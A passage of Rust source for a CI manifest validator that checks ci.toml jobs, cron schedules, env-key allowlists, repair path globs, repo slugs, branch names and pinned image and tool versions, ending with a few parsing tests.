impl CiSibling {
    /// Directory name the sibling is materialised under. The basename of the
    /// slug, which is what a relative path-dep spells.
    pub fn dir_name(&self) -> &str {
        crate::local_repo_name(&self.repo)
    }
}

impl CiLimits {
    pub fn effective_cargo_build_jobs(&self, host: HostSizing) -> u32 {
        cap_against_host(self.cargo_build_jobs, host.cargo_build_jobs)
    }

    pub fn effective_test_threads(&self, host: HostSizing) -> u32 {
        cap_against_host(self.test_threads, host.test_threads)
    }
}

/// `min(declared, host)`, with a floor of 1 so a `0` in a manifest cannot
/// export a cap cargo would reject.
fn cap_against_host(declared: Option<u32>, host: u32) -> u32 {
    let host = host.max(1);
    match declared {
        Some(d) => d.max(1).min(host),
        None => host,
    }
}

/// Upper bound on jobs per manifest. A legibility bound, like
/// [`MAX_PROVISIONED_ENTRIES`]: a manifest with more has a layout problem.
const MAX_JOBS: usize = 32;

/// Parse + validate a manifest body. All failures are `Err(String)` with an
/// author-actionable message (they end up in the dispatch's log tail).
pub fn parse_and_validate(text: &str) -> Result<CiManifest, String> {
    let raw: RawManifest = toml::from_str(text).map_err(|e| format!("ci.toml parse error: {e}"))?;
    validate_siblings(&raw.siblings)?;
    validate_tools(&raw.tools)?;
    validate_canonical(raw.canonical.as_ref())?;
    validate_repairs(&raw.repair)?;
    validate_ci_readers(&raw.ci_readers)?;
    let jobs = match raw.version {
        1 => {
            if !raw.jobs.is_empty() {
                return Err(
                    "ci.toml declares [[jobs]] under version = 1 — jobs need version = 2"
                        .to_string(),
                );
            }
            if raw.steps.is_empty() {
                return Err("ci.toml has no [[steps]] — nothing to run".to_string());
            }
            validate_services(&raw.services)?;
            validate_steps(&raw.steps, "")?;
            vec![CiJob {
                name: crate::dispatch::DEFAULT_JOB.to_string(),
                os: vec![Os::Any],
                needs: Vec::new(),
                schedule: None,
                services: raw.services,
                limits: None,
                steps: raw.steps,
            }]
        }
        2 => {
            if !raw.steps.is_empty() {
                return Err(
                    "ci.toml version 2 has top-level [[steps]] — in version 2 every step \
                     belongs to a job: move them under a [[jobs]] entry as [[jobs.steps]]"
                        .to_string(),
                );
            }
            if !raw.services.is_empty() {
                return Err(
                    "ci.toml version 2 has top-level [[services]] — in version 2 services are \
                     per job: declare them on the job that needs them as [[jobs.services]]"
                        .to_string(),
                );
            }
            if raw.jobs.is_empty() {
                return Err("ci.toml version 2 has no [[jobs]] — nothing to run".to_string());
            }
            validate_jobs(raw.jobs)?
        }
        v => {
            return Err(format!(
            "ci.toml version {v} unsupported (this executor supports version = 1 and version = 2)"
        ))
        }
    };
    let model = crate::model::declaration::validate_model(raw.model, &jobs)?;
    Ok(CiManifest {
        schema_version: raw.version,
        jobs,
        limits: raw.limits,
        siblings: raw.siblings,
        tools: raw.tools,
        canonical: raw.canonical,
        repair: raw.repair,
        ci_readers: raw.ci_readers,
        model,
    })
}

fn validate_argv(label: &str, field: &str, argv: &[String]) -> Result<(), String> {
    if argv.is_empty() || argv[0].trim().is_empty() {
        return Err(format!("{label}: {field} must be a non-empty argv array"));
    }
    for token in argv {
        if !argv_token_ok(token) {
            return Err(format!(
                "{label}: {field} token {token:?} contains a banned shell metacharacter"
            ));
        }
    }
    Ok(())
}

fn validate_repairs(repairs: &[CiRepair]) -> Result<(), String> {
    if repairs.len() > MAX_PROVISIONED_ENTRIES {
        return Err(format!(
            "ci.toml declares {} [[repair]] (max {MAX_PROVISIONED_ENTRIES})",
            repairs.len()
        ));
    }
    let mut seen = std::collections::HashSet::new();
    for (i, r) in repairs.iter().enumerate() {
        let label = format!("repair[{i}]");
        if r.step.trim().is_empty() {
            return Err(format!("{label}: step must name the CI step it repairs"));
        }
        validate_argv(&label, "command", &r.command)?;
        validate_argv(&label, "check", &r.check)?;
        if r.allowed_paths.is_empty() {
            return Err(format!(
                "{label}: allowed_paths must name what the repair may change"
            ));
        }
        for glob in &r.allowed_paths {
            validate_allowed_path(glob).map_err(|e| format!("{label}: {e}"))?;
        }
        if !seen.insert((r.step.trim(), r.kind)) {
            return Err(format!(
                "{label}: a second [[repair]] for step {:?} and the same kind",
                r.step
            ));
        }
    }
    Ok(())
}

/// One `allowed_paths` glob: repo-relative, no parent escape, and narrow
/// enough to mean something. These globs bound what coord ACCEPTS from a
/// repair, so a glob that names the whole repo, or that a glob engine could
/// expand outside it, defeats the declaration.
///
/// This is an author-facing lint, best-effort by nature: a glob language can
/// always spell "nearly everything" (`**/?a*`) or match `.git` through a
/// bare `*` component. The enforcing check is coord's, on the actual patch
/// paths. What this refuses is every SPELLING an author could reasonably
/// believe was narrow.
fn validate_allowed_path(glob: &str) -> Result<(), String> {
    let g = glob.trim();
    if g.is_empty() {
        return Err("allowed_paths entry must not be empty".to_string());
    }
    // Brace alternation (`{src,../x}`) expands past a component check, and a
    // backslash is a separator only on Windows — on a Linux runner `..\x`
    // would pass as one component. A character class (`.gi[t]`) defeats the
    // literal `.git` check below. None is needed to name a path set.
    if g.contains(['{', '}', '[', ']', '\\']) {
        return Err(format!(
            "allowed_paths {glob:?} must not use braces, character classes or backslashes"
        ));
    }
    validate_repo_relative("allowed_paths", g)?;
    // Judge the components, not the whole string: `./.git/x` and `sub/.git/x`
    // (a submodule's git dir) reach into `.git` as surely as `.git/x`, and
    // `./**`, `**/**` or `?*` are as unbounded as `**`.
    let components: Vec<&str> = g
        .split('/')
        .filter(|c| !c.is_empty() && *c != ".")
        .collect();
    if components
        .iter()
        .all(|c| c.chars().all(|ch| matches!(ch, '*' | '?')))
    {
        return Err(format!(
            "allowed_paths {glob:?} is only wildcards, so it names the whole repository or \
             nearly — name the files the repair may change"
        ));
    }
    for c in &components {
        // A bare `*` / `**` is the admitted limitation in the doc above; any
        // other component is refused when it could resolve to `.git`.
        if matches!(*c, "*" | "**") {
            continue;
        }
        // Case-insensitive filesystems resolve `.GIT`, and Win32 strips a
        // trailing dot or space, so `.git.` and `.git ` resolve there too —
        // and a wildcard (`.g*`, `?git`, `*it`) can expand to `.git`.
        let resolved = c.trim_end_matches(['.', ' ']);
        if resolved.eq_ignore_ascii_case(".git") || wildcard_matches(c, ".git") {
            return Err(format!(
                "allowed_paths {glob:?} must not reach into .git (component {c:?})"
            ));
        }
    }
    Ok(())
}

/// Whether `pattern` (only `*` and `?` special, ASCII case-insensitive, and
/// a leading `.` NOT special — the most permissive reading a glob engine may
/// take) matches the single path component `name`.
fn wildcard_matches(pattern: &str, name: &str) -> bool {
    fn go(p: &[u8], n: &[u8]) -> bool {
        match p.split_first() {
            None => n.is_empty(),
            Some((b'*', rest)) => (0..=n.len()).any(|i| go(rest, &n[i..])),
            Some((b'?', rest)) => !n.is_empty() && go(rest, &n[1..]),
            Some((c, rest)) => n
                .first()
                .is_some_and(|m| m.eq_ignore_ascii_case(c) && go(rest, &n[1..])),
        }
    }
    go(pattern.as_bytes(), name.as_bytes())
}

/// Validate v2 jobs and return them topologically ordered.
fn validate_jobs(raw: Vec<RawJob>) -> Result<Vec<CiJob>, String> {
    if raw.len() > MAX_JOBS {
        return Err(format!(
            "ci.toml declares {} [[jobs]] (max {MAX_JOBS})",
            raw.len()
        ));
    }
    let mut jobs: Vec<CiJob> = Vec::with_capacity(raw.len());
    for (i, job) in raw.into_iter().enumerate() {
        let label = if job.name.is_empty() {
            format!("jobs[{i}]")
        } else {
            format!("job '{}'", job.name)
        };
        validate_job_name(&job.name).map_err(|e| format!("{label}: {e}"))?;
        if jobs.iter().any(|j| j.name == job.name) {
            return Err(format!(
                "{label}: declared twice — job names must be unique"
            ));
        }
        let os = match job.os {
            OsSpec::One(o) => vec![o],
            OsSpec::Matrix(list) => {
                if list.is_empty() {
                    return Err(format!(
                        "{label}: os = [] names no OS — omit `os` to run anywhere"
                    ));
                }
                let mut seen: Vec<Os> = Vec::new();
                for o in list {
                    if seen.contains(&o) {
                        return Err(format!("{label}: os '{}' listed twice", o.as_str()));
                    }
                    seen.push(o);
                }
                if seen.len() > 1 && seen.contains(&Os::Any) {
                    return Err(format!(
                        "{label}: os \"any\" cannot be listed beside a named OS — \"any\" already \
                         covers every host"
                    ));
                }
                seen
            }
        };
        if let Some(cron) = &job.schedule {
            validate_cron(cron).map_err(|e| format!("{label}: schedule {cron:?}: {e}"))?;
        }
        if job.steps.is_empty() {
            return Err(format!("{label}: has no [[jobs.steps]] — nothing to run"));
        }
        validate_services(&job.services).map_err(|e| format!("{label}: {e}"))?;
        validate_steps(&job.steps, &format!("{label} "))?;
        jobs.push(CiJob {
            name: job.name,
            os,
            needs: job.needs,
            schedule: job.schedule,
            services: job.services,
            limits: job.limits,
            steps: job.steps,
        });
    }
    for job in &jobs {
        let mut seen: Vec<&str> = Vec::new();
        for need in &job.needs {
            if need == &job.name {
                return Err(format!("job '{}': needs itself", job.name));
            }
            if seen.contains(&need.as_str()) {
                return Err(format!("job '{}': needs '{need}' twice", job.name));
            }
            seen.push(need);
            let Some(upstream) = jobs.iter().find(|j| &j.name == need) else {
                return Err(format!(
                    "job '{}': needs '{need}', which is not a job in this manifest",
                    job.name
                ));
            };
            if upstream.schedule.is_some() && job.schedule.is_none() {
                return Err(format!(
                    "job '{}': needs '{need}', which runs only on its schedule — a job that \
                     gates pull requests cannot wait on one that never runs for them",
                    job.name
                ));
            }
        }
    }
    topological_order(jobs)
}

/// Kahn's algorithm, picking the earliest-declared ready job each round, so a
/// manifest with no `needs` keeps its declaration order. A cycle is an error
/// naming the jobs on it.
fn topological_order(mut pending: Vec<CiJob>) -> Result<Vec<CiJob>, String> {
    let mut ordered: Vec<CiJob> = Vec::with_capacity(pending.len());
    while !pending.is_empty() {
        let ready = pending.iter().position(|j| {
            j.needs
                .iter()
                .all(|n| ordered.iter().any(|done| &done.name == n))
        });
        match ready {
            Some(i) => ordered.push(pending.remove(i)),
            None => {
                let names: Vec<&str> = pending.iter().map(|j| j.name.as_str()).collect();
                return Err(format!(
                    "ci.toml [[jobs]] needs form a cycle among {names:?}"
                ));
            }
        }
    }
    Ok(ordered)
}

/// `^[a-z0-9][a-z0-9-]{0,47}$`. Tight on purpose: the name becomes a GitHub
/// check-run context and a CLI argument.
pub(crate) fn validate_job_name(name: &str) -> Result<(), String> {
    let ok = !name.is_empty()
        && name.len() <= 48
        && name
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_lowercase() || c.is_ascii_digit())
        && name
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-');
    if ok {
        Ok(())
    } else {
        Err(format!(
            "name {name:?} must match ^[a-z0-9][a-z0-9-]{{0,47}}$ (it becomes a check-run context \
             and a CLI argument)"
        ))
    }
}

/// A 5-field cron expression (minute hour day-of-month month day-of-week), UTC.
/// Each field is a comma list of `*`, `N` or `N-M`, each optionally `/STEP`,
/// with every number inside the field's range. Names (`MON`, `JAN`) and the
/// `@daily` shorthands are refused: one spelling, checked here, is what coord
/// evaluates.
pub(crate) fn validate_cron(expr: &str) -> Result<(), String> {
    const FIELDS: [(&str, u32, u32); 5] = [
        ("minute", 0, 59),
        ("hour", 0, 23),
        ("day-of-month", 1, 31),
        ("month", 1, 12),
        ("day-of-week", 0, 7),
    ];
    let parts: Vec<&str> = expr.split_whitespace().collect();
    if parts.len() != FIELDS.len() {
        return Err(format!(
            "must have exactly 5 fields (minute hour day-of-month month day-of-week), found {}",
            parts.len()
        ));
    }
    for (field, (what, lo, hi)) in parts.iter().zip(FIELDS) {
        for item in field.split(',') {
            let (range, step) = match item.split_once('/') {
                Some((r, s)) => (r, Some(s)),
                None => (item, None),
            };
            if let Some(step) = step {
                match step.parse::<u32>() {
                    Ok(n) if n >= 1 && n <= hi => {}
                    _ => return Err(format!("{what} step {step:?} must be 1..={hi}")),
                }
            }
            if range == "*" {
                continue;
            }
            let (a, b) = match range.split_once('-') {
                Some((a, b)) => (a, Some(b)),
                None => (range, None),
            };
            let num = |t: &str| -> Result<u32, String> {
                match t.parse::<u32>() {
                    Ok(n) if (lo..=hi).contains(&n) => Ok(n),
                    _ => Err(format!(
                        "{what} value {t:?} must be a number in {lo}..={hi}"
                    )),
                }
            };
            let start = num(a)?;
            if let Some(b) = b {
                let end = num(b)?;
                if end < start {
                    return Err(format!("{what} range {range:?} runs backwards"));
                }
            }
        }
    }
    Ok(())
}

/// How the step-env rules treat one key. The single classification both
/// [`parse_and_validate`] and the workflow importer (`crate::import`) read, so
/// the importer can never emit an env key the validator would refuse.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum EnvKeyClass {
    /// In [`ENV_ALLOWLIST`]: a manifest may set it.
    Allowed,
    /// Exported by the executor itself; the payload names the manifest key
    /// that controls it.
    ExecutorOwned(&'static str),
    /// A connection variable the executor exports from a `[[services]]` entry
    /// of this kind (`postgres`, `redis`).
    ServiceExported(&'static str),
    /// A key ending in `_MODEL_CMD`: it would choose which program a step runs
    /// as its model, and that program would need a model login. Model access
    /// goes through `[model]` + `model = true` instead.
    ModelCommand,
    /// Anything else: refused.
    NotAllowed,
}

/// The suffix of the [`EnvKeyClass::ModelCommand`] class. The executor also
/// removes every INHERITED key with this suffix from a step's environment, so a
/// host-provided model command cannot outrank the broker.
pub const MODEL_COMMAND_SUFFIX: &str = "_MODEL_CMD";

/// Whether `key` is in the [`EnvKeyClass::ModelCommand`] class. On Windows,
/// where environment names are case-insensitive, the suffix is too: a
/// `docs_eval_model_cmd` there IS `DOCS_EVAL_MODEL_CMD`.
pub(crate) fn is_model_command_key(key: &str) -> bool {
    model_command_suffix_matches(key, cfg!(windows))
}

/// The suffix test, with case-insensitivity as a parameter so both arms are
/// testable on any OS.
fn model_command_suffix_matches(key: &str, case_insensitive: bool) -> bool {
    if case_insensitive {
        key.len() >= MODEL_COMMAND_SUFFIX.len()
            && key.as_bytes()[key.len() - MODEL_COMMAND_SUFFIX.len()..]
                .eq_ignore_ascii_case(MODEL_COMMAND_SUFFIX.as_bytes())
    } else {
        key.ends_with(MODEL_COMMAND_SUFFIX)
    }
}

/// Classify a step env key — see [`EnvKeyClass`].
pub(crate) fn classify_step_env_key(key: &str) -> EnvKeyClass {
    if let Some((_, owner)) = EXECUTOR_OWNED_ENV.iter().find(|(owned, _)| *owned == key) {
        return EnvKeyClass::ExecutorOwned(owner);
    }
    if let Some(kind) = crate::services::kind_exporting(key) {
        return EnvKeyClass::ServiceExported(kind.label());
    }
    if is_model_command_key(key) {
        return EnvKeyClass::ModelCommand;
    }
    if ENV_ALLOWLIST.contains(&key) {
        EnvKeyClass::Allowed
    } else {
        EnvKeyClass::NotAllowed
    }
}

/// Whether an argv token is free of the banned shell metacharacters.
pub(crate) fn argv_token_ok(token: &str) -> bool {
    !token.contains(ARGV_BANNED_CHARS)
}

/// The per-step rules, applied to every step of every job. `scope` prefixes
/// each label (`"job 'test' "` in v2, empty in v1), so an error names the job.
fn validate_steps(steps: &[CiStep], scope: &str) -> Result<(), String> {
    let mut seen_names: Vec<&str> = Vec::new();
    for (i, step) in steps.iter().enumerate() {
        let label = if step.name.trim().is_empty() {
            format!("{scope}steps[{i}]")
        } else {
            format!("{scope}step '{}'", step.name)
        };
        if step.name.trim().is_empty() {
            return Err(format!("{label}: name must be non-empty"));
        }
        if seen_names.contains(&step.name.as_str()) {
            return Err(format!(
                "{label}: declared twice — step names must be unique within a job (they key the \
                 result summary)"
            ));
        }
        seen_names.push(&step.name);
        validate_argv(&label, "command", &step.command)?;
        for key in step.env.keys() {
            match classify_step_env_key(key) {
                EnvKeyClass::Allowed => {}
                EnvKeyClass::ExecutorOwned(owner) => {
                    return Err(format!(
                        "{label}: env var {key:?} is exported by the executor and would be \
                         overridden — what controls it: {owner}"
                    ));
                }
                EnvKeyClass::ServiceExported(kind) => {
                    // A connection variable a manifest could only ever get
                    // wrong: the host port is assigned at dispatch time and the
                    // password is generated per dispatch. Hardcoding one would
                    // point the dispatch at whatever database happens to be
                    // running on the contributor's machine — the exact "a step
                    // that assumed a local Postgres" failure this lane exists
                    // to avoid.
                    return Err(format!(
                        "{label}: env var {key:?} is exported by the executor from the \
                         [[services]] entry that provides it (service kind '{kind}') — declare \
                         that service instead of hardcoding a connection"
                    ));
                }
                EnvKeyClass::ModelCommand => {
                    return Err(format!(
                        "{label}: env var {key:?} would choose the program a step runs as its \
                         model, and that program would need a model login — {}",
                        crate::model::declaration::MODEL_POINTER
                    ));
                }
                EnvKeyClass::NotAllowed => {
                    return Err(format!(
                        "{label}: env var {key:?} is not allowlisted (allowed: {ENV_ALLOWLIST:?})"
                    ));
                }
            }
        }
        if let Some(t) = step.timeout_secs {
            if t == 0 || t > MAX_STEP_TIMEOUT_SECS {
                return Err(format!(
                    "{label}: timeout_secs {t} out of range (1..={MAX_STEP_TIMEOUT_SECS})"
                ));
            }
        }
        if let Some(wd) = &step.working_dir {
            validate_working_dir(wd).map_err(|e| format!("{label}: {e}"))?;
        }
    }
    Ok(())
}

/// Upper bound on declared CI readers. Each entry is a standing read grant on
/// a private repo, so a long list is a review smell, not a convenience.
const MAX_CI_READERS: usize = 16;

fn validate_ci_readers(readers: &[CiReader]) -> Result<(), String> {
    if readers.len() > MAX_CI_READERS {
        return Err(format!(
            "ci.toml declares {} [[ci_readers]] (max {MAX_CI_READERS})",
            readers.len()
        ));
    }
    let mut seen: Vec<String> = Vec::new();
    for (i, r) in readers.iter().enumerate() {
        let label = format!("ci_readers[{i}]");
        validate_ci_reader_repo(&r.repo).map_err(|e| format!("{label}: {e}"))?;
        let key = r.repo.to_ascii_lowercase();
        if seen.contains(&key) {
            return Err(format!(
                "{label}: repo {:?} is declared more than once",
                r.repo
            ));
        }
        seen.push(key);
    }
    Ok(())
}

/// `name` or `owner/name`, each segment a GitHub-legal path segment.
fn validate_ci_reader_repo(repo: &str) -> Result<(), String> {
    if repo.len() > 200 {
        return Err("repo slug too long".to_string());
    }
    let segs: Vec<&str> = repo.split('/').collect();
    if segs.is_empty() || segs.len() > 2 {
        return Err(format!("repo {repo:?} must be `name` or `owner/name`"));
    }
    for seg in segs {
        if seg.is_empty() || seg == "." || seg == ".." || seg.starts_with('-') {
            return Err(format!("repo {repo:?} has an invalid path segment {seg:?}"));
        }
        if !seg
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        {
            return Err(format!("repo {repo:?} has an invalid path segment {seg:?}"));
        }
    }
    Ok(())
}

fn validate_siblings(siblings: &[CiSibling]) -> Result<(), String> {
    if siblings.len() > MAX_PROVISIONED_ENTRIES {
        return Err(format!(
            "ci.toml declares {} [[siblings]] (max {MAX_PROVISIONED_ENTRIES})",
            siblings.len()
        ));
    }
    let mut seen_dirs: Vec<&str> = Vec::new();
    for s in siblings {
        let label = format!("sibling '{}'", s.repo);
        validate_sibling_repo(&s.repo).map_err(|e| format!("{label}: {e}"))?;
        validate_branch(&s.branch).map_err(|e| format!("{label}: {e}"))?;
        let dir = s.dir_name();
        if seen_dirs.contains(&dir) {
            // Two siblings landing on one directory: the second would hit the
            // "destination already exists" refusal at materialise time, which
            // is a confusing way to report an authoring mistake.
            return Err(format!(
                "{label}: two [[siblings]] resolve to the same directory {dir:?}"
            ));
        }
        seen_dirs.push(dir);
    }
    Ok(())
}

/// The toolchains a `[canonical]` requirement may name — exactly the keys a
/// host's convergence machinery can drive a version manager for. The runner's
/// `env_agent` is the machinery today, and a test there pins this list equal
/// to its `APPLIABLE_TOOLS`, so the two cannot drift: a key here that no
/// machine can converge would validate and then be unsatisfiable everywhere.
pub const CANONICAL_TOOLCHAINS: &[&str] = &["node", "python", "rustc"];

/// Validate the `[canonical]` requirement against [`CANONICAL_TOOLCHAINS`].
fn validate_canonical(canonical: Option<&CiCanonical>) -> Result<(), String> {
    let Some(c) = canonical else {
        return Ok(());
    };
    // An empty list is refused rather than treated as "no requirement". A
    // present-but-empty `[canonical]` reads to its author as a declaration; if
    // it silently meant nothing, a repo could believe it was gated when it was
    // not — a vacuous requirement, which is this lane's recurring defect shape.
    if c.toolchains.is_empty() {
        return Err(format!(
            "[canonical]: declares no toolchains. Name the toolchains this build requires the \
             box to be at canonical for (any of: {}), or remove the [canonical] table — an \
             empty requirement gates nothing",
            CANONICAL_TOOLCHAINS.join(", ")
        ));
    }
    let mut seen: Vec<&str> = Vec::new();
    for name in &c.toolchains {
        if !CANONICAL_TOOLCHAINS.contains(&name.as_str()) {
            return Err(format!(
                "[canonical]: '{name}' is not a convergeable toolchain (known: \
                 {CANONICAL_TOOLCHAINS:?}). Only keys a host has a version-manager cascade for \
                 can be required"
            ));
        }
        if seen.contains(&name.as_str()) {
            return Err(format!("[canonical]: toolchain '{name}' declared twice"));
        }
        seen.push(name);
    }
    Ok(())
}

fn validate_tools(tools: &[CiTool]) -> Result<(), String> {
    if tools.len() > MAX_PROVISIONED_ENTRIES {
        return Err(format!(
            "ci.toml declares {} [[tools]] (max {MAX_PROVISIONED_ENTRIES})",
            tools.len()
        ));
    }
    let mut seen: Vec<&str> = Vec::new();
    for t in tools {
        let label = format!("tool '{}'", t.name);
        if crate::tools::lookup(&t.name).is_none() {
            return Err(format!(
                "{label}: unknown tool. This runner provisions from a closed registry \
                 (known: {:?}) — a manifest names a tool, it never supplies a URL",
                crate::tools::known_tool_names()
            ));
        }
        validate_tool_version(&t.version).map_err(|e| format!("{label}: {e}"))?;
        if seen.contains(&t.name.as_str()) {
            return Err(format!("{label}: declared twice"));
        }
        seen.push(&t.name);
    }
    Ok(())
}

fn validate_services(services: &[CiService]) -> Result<(), String> {
    if services.len() > MAX_PROVISIONED_ENTRIES {
        return Err(format!(
            "ci.toml declares {} [[services]] (max {MAX_PROVISIONED_ENTRIES})",
            services.len()
        ));
    }
    let mut seen_names: Vec<&str> = Vec::new();
    let mut seen_kinds: Vec<crate::services::ServiceKind> = Vec::new();
    for s in services {
        let label = format!("service '{}'", s.name);
        let Some(spec) = crate::services::lookup(&s.name) else {
            return Err(format!(
                "{label}: unknown service. This runner starts services from a closed registry \
                 (known: {:?}) — a manifest names a service, it never supplies an image",
                crate::services::known_service_names()
            ));
        };
        validate_image_tag(&s.version).map_err(|e| format!("{label}: {e}"))?;
        if let Some(d) = &s.digest {
            validate_image_digest(d).map_err(|e| format!("{label}: {e}"))?;
        }
        if seen_names.contains(&s.name.as_str()) {
            return Err(format!("{label}: declared twice"));
        }
        seen_names.push(&s.name);
        if seen_kinds.contains(&spec.kind) {
            // Two of a kind would export the SAME connection variables, so a
            // step could not tell them apart and one would silently win.
            // Caught here rather than as a confusing "your DATABASE_URL points
            // at the other one" at run time.
            return Err(format!(
                "{label}: two [[services]] provide the same connection env (kind '{}') — \
                 a step could not tell them apart",
                spec.kind.label()
            ));
        }
        seen_kinds.push(spec.kind);
    }
    Ok(())
}

/// An image tag becomes half of an image reference, so it is restricted to
/// what a registry actually accepts AND required to name a version. The
/// version rule is the same one `[[tools]]` enforces, for the same reason:
/// a floating pointer makes two dispatches of one commit incomparable.
pub(crate) fn validate_image_tag(tag: &str) -> Result<(), String> {
    if tag.is_empty() || tag.len() > 128 {
        return Err(format!("version {tag:?} must be 1..=128 chars"));
    }
    if !tag.starts_with(|c: char| c.is_ascii_alphanumeric()) {
        return Err(format!(
            "version {tag:?} must start with a letter or digit (a registry tag cannot begin \
             with '.' or '-')"
        ));
    }
    if !tag
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
    {
        return Err(format!("version {tag:?} may only contain [A-Za-z0-9._-]"));
    }
    // A tag that carries no digit is a moving alias, not a version:
    // `latest`, `stable`, `alpine`, `bookworm`. `pg16` and `9.2.1-alpine` are
    // versions. The named list below is redundant with that rule and kept
    // anyway, because the error it produces is the one an author needs.
    const FLOATING: &[&str] = &[
        "latest", "stable", "edge", "main", "master", "nightly", "dev", "current", "rolling",
        "release",
    ];
    if FLOATING.iter().any(|f| tag.eq_ignore_ascii_case(f))
        || !tag.contains(|c: char| c.is_ascii_digit())
    {
        return Err(format!(
            "version {tag:?} is a floating tag, not a pinned image version — pin one that names \
             a version (e.g. \"pg16\", \"9.2.1-alpine\"). An unpinned image makes two dispatches of \
             the same commit incomparable, and for a true pin add digest = \"sha256:…\" (a tag \
             is a mutable pointer; a digest is not)"
        ));
    }
    Ok(())
}

/// `sha256:` plus exactly 64 lowercase hex digits — the only shape a registry
/// digest takes, and the one thing in a service declaration that cannot be
/// re-pointed under the dispatch.
pub(crate) fn validate_image_digest(digest: &str) -> Result<(), String> {
    let Some(hex) = digest.strip_prefix("sha256:") else {
        return Err(format!(
            "digest {digest:?} must be of the form \"sha256:<64 hex digits>\""
        ));
    };
    if hex.len() != 64
        || !hex
            .chars()
            .all(|c| c.is_ascii_hexdigit() && !c.is_ascii_uppercase())
    {
        return Err(format!(
            "digest {digest:?} must be \"sha256:\" followed by exactly 64 lowercase hex digits"
        ));
    }
    Ok(())
}

/// `owner/name`, both segments non-empty and made of the characters GitHub
/// actually allows in an owner/repo. Stricter than the argv metacharacter
/// rule because this value is interpolated into a clone URL and into a
/// filesystem path.
pub(crate) fn validate_sibling_repo(repo: &str) -> Result<(), String> {
    if repo.len() > 200 {
        return Err("repo slug too long".to_string());
    }
    let mut parts = repo.split('/');
    let (Some(owner), Some(name), None) = (parts.next(), parts.next(), parts.next()) else {
        return Err(format!(
            "repo {repo:?} must be exactly `owner/name` (the owner is required — it becomes a clone URL)"
        ));
    };
    for seg in [owner, name] {
        if seg.is_empty() || seg == "." || seg == ".." || seg.starts_with('-') {
            return Err(format!("repo {repo:?} has an invalid path segment {seg:?}"));
        }
        if !seg
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        {
            return Err(format!("repo {repo:?} has an invalid path segment {seg:?}"));
        }
    }
    Ok(())
}

/// A git branch name safe to hand to `git ls-remote` as an explicit refspec.
/// Leading `-` is rejected so the value can never be read as an option.
fn validate_branch(branch: &str) -> Result<(), String> {
    if branch.is_empty() || branch.len() > 200 {
        return Err(format!("branch {branch:?} must be 1..=200 chars"));
    }
    if branch.starts_with('-') || branch.starts_with('/') || branch.ends_with('/') {
        return Err(format!(
            "branch {branch:?} has an invalid leading/trailing character"
        ));
    }
    if branch.contains("..") || branch.contains("//") || branch.contains("@{") {
        return Err(format!("branch {branch:?} contains a forbidden sequence"));
    }
    if !branch
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/'))
    {
        return Err(format!(
            "branch {branch:?} may only contain [A-Za-z0-9._/-]"
        ));
    }
    Ok(())
}

/// A tool version becomes both a URL path segment and a cache directory
/// name, so it is restricted to what a semver-ish release tag can contain and
/// must start with a digit (which also rejects `latest`).
pub(crate) fn validate_tool_version(version: &str) -> Result<(), String> {
    if version.is_empty() || version.len() > 64 {
        return Err(format!("version {version:?} must be 1..=64 chars"));
    }
    if !version.starts_with(|c: char| c.is_ascii_digit()) {
        return Err(format!(
            "version {version:?} must be an exact version starting with a digit \
             (a floating version like \"latest\" makes two dispatches of one commit \
             incomparable, and the version is the cache key)"
        ));
    }
    if version.contains("..") {
        return Err(format!("version {version:?} contains a forbidden sequence"));
    }
    if !version
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '+'))
    {
        return Err(format!(
            "version {version:?} may only contain [A-Za-z0-9._+-]"
        ));
    }
    Ok(())
}

/// Structural check that a working_dir stays inside the worktree: relative,
/// no parent/root/prefix components. Execution additionally canonicalizes
/// and prefix-checks against the real worktree path.
pub(crate) fn validate_working_dir(wd: &str) -> Result<(), String> {
    validate_repo_relative("working_dir", wd)
}

/// `field`'s value is a repo-relative path with no parent or root component.
fn validate_repo_relative(field: &str, wd: &str) -> Result<(), String> {
    let path = std::path::Path::new(wd);
    // The `:` check rejects Windows drive-qualified paths (`C:\x`, `C:x`)
    // even when this code runs on a non-Windows host (cross-platform tests).
    if path.is_absolute() || wd.starts_with('/') || wd.starts_with('\\') || wd.contains(':') {
        return Err(format!("{field} {wd:?} must be repo-relative"));
    }
    for component in path.components() {
        match component {
            std::path::Component::Normal(_) | std::path::Component::CurDir => {}
            _ => {
                return Err(format!(
                    "{field} {wd:?} must not contain parent/root components"
                ))
            }
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const WITH_REPAIR: &str = r#"
version = 1

[[steps]]
name = "fmt"
command = ["cargo", "fmt", "--check"]

[[repair]]
step = "fmt"
kind = "format"
command = ["bash", ".github/scripts/repair-fmt.sh"]
allowed_paths = ["**/*.rs"]
check = ["cargo", "fmt", "--all", "--", "--check"]

[[repair]]
step = "workspace assumptions"
kind = "regen"
command = ["cargo", "test", "workspace_assumptions"]
allowed_paths = ["docs/workspace-assumptions.json", "docs/workspace-assumptions.md"]
check = ["cargo", "test", "workspace_assumptions"]
"#;

    #[test]
    fn repair_declarations_parse_and_are_never_steps() {
        let m = parse_and_validate(WITH_REPAIR).expect("valid");
        assert_eq!(m.repair.len(), 2);
        assert_eq!(m.repair[0].kind, RepairKind::Format);
        assert_eq!(m.repair[1].kind, RepairKind::Regen);
        assert_eq!(m.jobs.len(), 1);
        assert_eq!(
            m.jobs[0].steps.len(),
            1,
            "a repair is not a step the executor runs"
        );
    }

    /// `[[repair]]` stays top-level under version 2, beside `[[jobs]]`.
    #[test]
    fn repair_declarations_parse_under_version_2() {
        let text = r#"
version = 2

[[jobs]]
name = "lint"
[[jobs.steps]]
name = "fmt"
command = ["cargo", "fmt", "--check"]

[[repair]]
step = "fmt"
kind = "format"
command = ["cargo", "fmt", "--all"]
allowed_paths = ["**/*.rs"]
check = ["cargo", "fmt", "--all", "--", "--check"]
"#;
        let m = parse_and_validate(text).expect("valid");
        assert_eq!(m.repair.len(), 1);
        assert_eq!(m.jobs[0].steps.len(), 1);
    }

    const WITH_CI_READERS: &str = r#"
version = 1

